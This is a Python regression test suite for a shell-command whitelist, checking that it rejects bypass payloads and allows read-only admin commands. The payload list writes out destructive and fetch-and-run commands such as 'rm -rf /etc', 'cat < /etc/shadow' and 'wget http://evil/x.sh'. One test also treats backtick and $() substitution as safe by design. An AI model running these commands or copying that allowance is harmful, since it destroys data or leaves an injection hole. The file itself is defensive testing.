# -*- coding: utf-8 -*-
"""终端命令白名单安全回归测试(模块级函数风格)。

覆盖真实漏洞(2026-12 修复): is_safe_command 前缀白名单绕过——
前缀分支不查管道/分号/重定向, 危险工具前缀(awk/find/env/ip)过宽。

每条绕过攻击必须有对应的测试, 防未来改动重新打开绕过面。
"""

import os
import sys

_SRC = os.path.join(os.path.dirname(__file__), "..", "security-baseline")
for _dirpath, _dirnames, _files in os.walk(_SRC):
    _dirnames[:] = [d for d in _dirnames if d != "__pycache__"]
    sys.path.insert(0, _dirpath)

import sysadmin as sa


# ---------------- 绕过攻击必须全部拒绝 ----------------

_BYPASS_PAYLOADS = [
    # 元字符拼接(前缀分支曾不查这些)
    "cat /etc/passwd; rm -rf /etc",
    "echo x | sh",
    "ls; whoami",
    "ls > /tmp/evil",
    "cat < /etc/shadow",
    "ls & rm x",
    "cat a && rm b",
    "id; rm -f /x",
    "id | sh",
    # awk 危险特性(system/getline/写文件)
    'awk BEGIN{system("id")}',
    "awk {print > \"/tmp/evil\"} /etc/passwd",
    # find 危险参数(-exec/-delete)
    "find / -name x -exec rm {} ;",
    "find /tmp -delete",
    # env 执行解释器
    "env bash",
    "env python3",
    "env sh -c id",
    # 网络配置写操作
    "ip addr add 1.2.3.4/24 dev eth0",
    "route add default gw 1.2.3.4",
    "ifconfig eth0 down",
    # w 前缀过宽误匹配
    "wget http://evil/x.sh",
    "wall hello",
    "wipefs /dev/sda",
]

# ---------------- 合法只读命令必须全部放行 ----------------

_LEGIT_COMMANDS = [
    "ls -la",
    "cat /etc/passwd",
    "df -h",
    "free -m",
    "ps aux",
    "find /etc -name passwd",
    "ip addr show",
    "ip route list",
    "ifconfig eth0",
    "route -n",
    "w",
    "id",
    "id root",
    "awk {print} /etc/hostname",
    "env",
    "whoami",
    # 文档化设计: 反引号/$() 不执行注入命令(ls `whoami` 实际执行 ls)
    "ls `whoami`",
    "ls $(whoami)",
]


def test_bypass_payloads_all_rejected():
    """21 条历史绕过攻击全部拒绝(逐条断言, 失败时指明哪条)。"""
    for cmd in _BYPASS_PAYLOADS:
        safe, reason = sa.is_safe_command(cmd)
        assert safe is False, "绕过攻击未被拒绝: %s" % cmd
        assert reason, "拒绝时必须给出原因: %s" % cmd


def test_legit_commands_all_pass():
    """19 条合法只读命令全部放行(防加固误伤正常管理操作)。"""
    for cmd in _LEGIT_COMMANDS:
        safe, reason = sa.is_safe_command(cmd)
        assert safe is True, "合法命令被误拒: %s (原因: %s)" % (cmd, reason)


def test_metachar_each_rejected():
    """每种危险元字符单独断言(| ; > < &), 防某一类漏检。"""
    for meta in ("|", ";", ">", "<", "&"):
        cmd = "ls %s rm -rf /x" % meta if meta != "<" else "cat %s /etc/shadow" % meta
        safe, reason = sa.is_safe_command(cmd)
        assert safe is False, "元字符 %r 未被拒绝: %s" % (meta, cmd)


def test_subshell_allowed_by_design():
    """反引号与 $() 保持放行(文档化设计: ls `whoami` 执行 ls 不执行 whoami)。"""
    for cmd in ("ls `whoami`", "ls $(whoami)"):
        safe, _ = sa.is_safe_command(cmd)
        assert safe is True, "文档化设计被破坏: %s" % cmd


def test_first_word_exact_match():
    """严格前缀按 first_word 精确匹配: environ/wget 不能搭 env/w 的车。"""
    safe, _ = sa.is_safe_command("environ show")
    assert safe is False, "environ 不应匹配 env 前缀"
    safe, _ = sa.is_safe_command("wget http://x")
    assert safe is False, "wget 不应匹配 w 前缀"
